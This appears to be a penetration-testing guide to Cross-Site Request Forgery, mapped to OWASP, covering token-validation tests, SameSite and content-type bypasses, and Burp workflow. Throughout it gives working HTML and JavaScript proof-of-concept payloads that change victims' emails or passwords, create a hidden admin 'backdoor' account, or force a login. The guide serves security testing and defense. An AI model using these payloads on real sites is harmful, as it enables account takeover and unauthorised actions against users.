# Cross-Site Request Forgery (CSRF)

> **OWASP Mapping:** WSTG-CLNT-05 — Testing for Cross-Site Request Forgery
> **OWASP Top 10:** A08:2021 — Software and Data Integrity Failures
> **CWE:** CWE-352
> **Detection Risk:** Low
> **Impact Risk:** High

---

## Strategic Overview

Cross-Site Request Forgery (CSRF) forces an authenticated user to execute unintended actions on a web application. The attack leverages the browser's automatic inclusion of credentials (cookies, HTTP authentication) with every request to a domain, regardless of the request's origin. If the target application relies solely on cookies for authentication and does not validate the request origin, any state-changing request can be forged by an attacker-controlled page.

CSRF impact scales with the victim's privilege level. Forging an admin's password change, user creation, or configuration modification can lead to full application takeover. While modern frameworks include CSRF protections by default, implementation gaps remain common — particularly in API endpoints, legacy code paths, and non-standard request flows.

## Technical Deep-Dive

### Conditions Required for CSRF

All three conditions must be met:

1. **Relevant action**: The application has a state-changing function the attacker wants to trigger (password change, fund transfer, settings modification)
2. **Cookie-based session handling**: The application uses cookies (or HTTP Basic auth) to identify the user, with no other unpredictable request parameters
3. **No unpredictable parameters**: The request contains no values the attacker cannot determine or guess (no CSRF tokens, no re-authentication)

### Testing for CSRF Token Presence and Validation

#### Step 1: Check if a CSRF token exists

Examine forms and AJAX requests for tokens:

```html
<!-- Token in hidden form field -->
<input type="hidden" name="csrf_token" value="a1b2c3d4e5f6">

<!-- Token in request header -->
X-CSRF-Token: a1b2c3d4e5f6
```

#### Step 2: Test token validation rigor

| Test | Method | Expected Result |
|---|---|---|
| Remove token entirely | Delete the parameter/header | Request should fail |
| Empty token value | Set `csrf_token=` | Request should fail |
| Different user's token | Use token from another session | Request should fail |
| Change one character | Modify a single char in the token | Request should fail |
| Use old token | Resubmit a previously used token | Depends on implementation |
| Token from different endpoint | Use token issued for a different form | Should fail if per-form tokens |
| HTTP method change | Switch POST to GET | Bypass if GET not checked |

### Token Bypass Techniques

#### Removing the Token

Many applications validate the token only if it is present:

```http
POST /change-email HTTP/1.1
Content-Type: application/x-www-form-urlencoded

email=attacker@evil.com
```

Simply omit the `csrf_token` parameter entirely.

#### Empty Token Value

```http
POST /change-email HTTP/1.1
Content-Type: application/x-www-form-urlencoded

email=attacker@evil.com&csrf_token=
```

#### Using Another User's Token

If tokens are not tied to sessions, any valid token works:

1. Create an attacker account
2. Extract a valid CSRF token from the attacker's session
3. Use that token in the CSRF exploit targeting the victim

#### Predictable Tokens

Check if tokens are:

- Sequential numbers
- Timestamps
- MD5/SHA1 of predictable values (username, session ID)
- Static per-user (never rotated)

### SameSite Cookie Bypass

#### SameSite=Lax (Default in Modern Browsers)

`Lax` allows cookies on top-level GET navigations from cross-site:

```html
<!-- This works with SameSite=Lax — top-level GET navigation -->
<a href="https://target.com/change-email?email=attacker@evil.com">Click here</a>

<!-- Auto-redirect via meta refresh -->
<meta http-equiv="refresh" content="0;url=https://target.com/change-email?email=evil@attacker.com">

<!-- Window.open for top-level navigation -->
<script>window.open('https://target.com/change-email?email=evil@attacker.com')</script>
```

If the application accepts state changes via GET, `SameSite=Lax` does not protect.

**Chrome Lax-by-default 2-minute window**: Chrome applies `Lax` to cookies that do not set an explicit `SameSite` attribute, but grants a 2-minute exemption for top-level POST requests after the cookie is set. This window can be exploited if the victim recently logged in.

#### SameSite=None

Cookies with `SameSite=None` provide no CSRF protection. Full cross-site request with cookies.

#### SameSite=Strict Bypass via Client-Side Redirect

If the target site has an open redirect or client-side redirect:

```html
<!-- Attacker page triggers redirect on target site -->
<script>
location = 'https://target.com/redirect?url=/change-email?email=evil@attacker.com';
</script>
```

The redirect happens within the target site's context, so `Strict` cookies are included.

### CSRF via GET Requests

If the application performs state changes via GET:

```html
<!-- Image tag (silent, no user interaction) -->
<img src="https://target.com/transfer?to=attacker&amount=10000" style="display:none">

<!-- Auto-submitting via JavaScript -->
<script>
new Image().src = 'https://target.com/transfer?to=attacker&amount=10000';
</script>
```

### CSRF via JSON Content-Type

Applications accepting `application/json` trigger a CORS preflight, which blocks cross-origin POST. Bypasses:

#### Content-Type Manipulation

If the server does not strictly validate Content-Type:

```html
<form action="https://target.com/api/change-email" method="POST" enctype="text/plain">
  <input name='{"email":"evil@attacker.com","x":"' value='"}' type="hidden">
  <input type="submit">
</form>
```

This sends `Content-Type: text/plain` (no preflight) with a body that looks like JSON:

```
{"email":"evil@attacker.com","x":"="}
```

#### Flash-Based Content-Type Override (Legacy)

Historically, Flash could set arbitrary Content-Type headers. Now deprecated but relevant for legacy assessment.

#### Navigator.sendBeacon

```javascript
navigator.sendBeacon('https://target.com/api/change-email',
  new Blob(['{"email":"evil@attacker.com"}'], {type: 'text/plain'}));
```

### Cross-Origin Form Submission

Standard HTML form with auto-submit:

```html
<html>
<body onload="document.forms[0].submit()">
  <form action="https://target.com/change-password" method="POST">
    <input type="hidden" name="new_password" value="hacked123">
    <input type="hidden" name="confirm_password" value="hacked123">
  </form>
</body>
</html>
```

For multiple parameters:

```html
<form action="https://target.com/admin/create-user" method="POST">
  <input type="hidden" name="username" value="backdoor">
  <input type="hidden" name="password" value="P@ssw0rd!">
  <input type="hidden" name="role" value="admin">
  <input type="hidden" name="email" value="attacker@evil.com">
</form>
<script>document.forms[0].submit();</script>
```

### Login CSRF

Force the victim to log into the attacker's account:

```html
<form action="https://target.com/login" method="POST">
  <input type="hidden" name="username" value="attacker">
  <input type="hidden" name="password" value="attackerpassword">
</form>
<script>document.forms[0].submit();</script>
```

Impact: The victim unknowingly uses the attacker's account, potentially entering sensitive data (payment info, addresses) that the attacker can later access.

### CSRF + Clickjacking Chains

When CSRF tokens are present but clickjacking is possible:

1. Frame the target page containing the action
2. Overlay transparent buttons/inputs to trick the user into performing the action
3. The legitimate CSRF token is included because the user interacts with the real page

See clickjacking.md for detailed techniques.

### PoC Generation for Reports

#### Basic Auto-Submit Form

```html
<!DOCTYPE html>
<html>
<head><title>CSRF PoC</title></head>
<body>
  <h1>Click the button</h1>
  <form id="csrf" action="https://target.com/change-email" method="POST">
    <input type="hidden" name="email" value="attacker@evil.com">
    <input type="submit" value="Submit">
  </form>
  <script>
    // Auto-submit after 1 second (or use document.forms[0].submit() immediately)
    setTimeout(function(){document.getElementById('csrf').submit()}, 1000);
  </script>
</body>
</html>
```

#### AJAX-Based PoC

```html
<script>
var xhr = new XMLHttpRequest();
xhr.open('POST', 'https://target.com/api/change-email', true);
xhr.withCredentials = true;
xhr.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
xhr.send('email=attacker@evil.com');
</script>
```

#### Fetch API PoC

```html
<script>
fetch('https://target.com/api/change-email', {
  method: 'POST',
  credentials: 'include',
  headers: {'Content-Type': 'application/x-www-form-urlencoded'},
  body: 'email=attacker@evil.com'
});
</script>
```

### Burp Suite Workflow

1. **CSRF PoC Generator**: Right-click any request in Burp > Engagement tools > Generate CSRF PoC. Burp creates an HTML page with auto-submit form.
2. **Scanner**: Active scanning identifies missing CSRF tokens and weak validation automatically.
3. **Repeater**: Test token validation by modifying/removing tokens and replaying requests.
4. **Match and Replace**: Add rules to strip CSRF tokens from all requests to test application behavior without tokens.

## Detection & Mitigation Awareness

Common CSRF defenses and their weaknesses:

| Defense | Bypass Potential |
|---|---|
| Synchronizer token (hidden field) | Test if validation is enforced, token tied to session |
| Double-submit cookie | If attacker can set cookies (subdomain, CRLF injection) |
| Referer/Origin header check | Header stripping, HTTPS->HTTP downgrade, subdomain bypass |
| SameSite cookies | GET-based actions, client-side redirects, 2-minute window |
| Custom request headers | Only protects AJAX requests, not form submissions |
| Re-authentication | Strong but rarely implemented for all actions |

Detection indicators:

- Cross-origin form submissions in access logs
- Referer header from unknown external domains
- State-changing requests via GET methods

## Cross-References

- [Clickjacking](clickjacking.md) — UI redressing to bypass CSRF tokens
- [CORS Misconfiguration](cors-misconfiguration.md) — Cross-origin request trust issues
- [OAuth/OIDC Attacks](../04-authentication-attacks/oauth-oidc-attacks.md) — OAuth CSRF (state parameter bypass)

## References

- OWASP Testing Guide: Testing for CSRF (WSTG-CLNT-05)
- PortSwigger Web Security Academy: CSRF
- CWE-352: Cross-Site Request Forgery
- OWASP CSRF Prevention Cheat Sheet
- SameSite Cookie RFC (draft-ietf-httpbis-rfc6265bis)
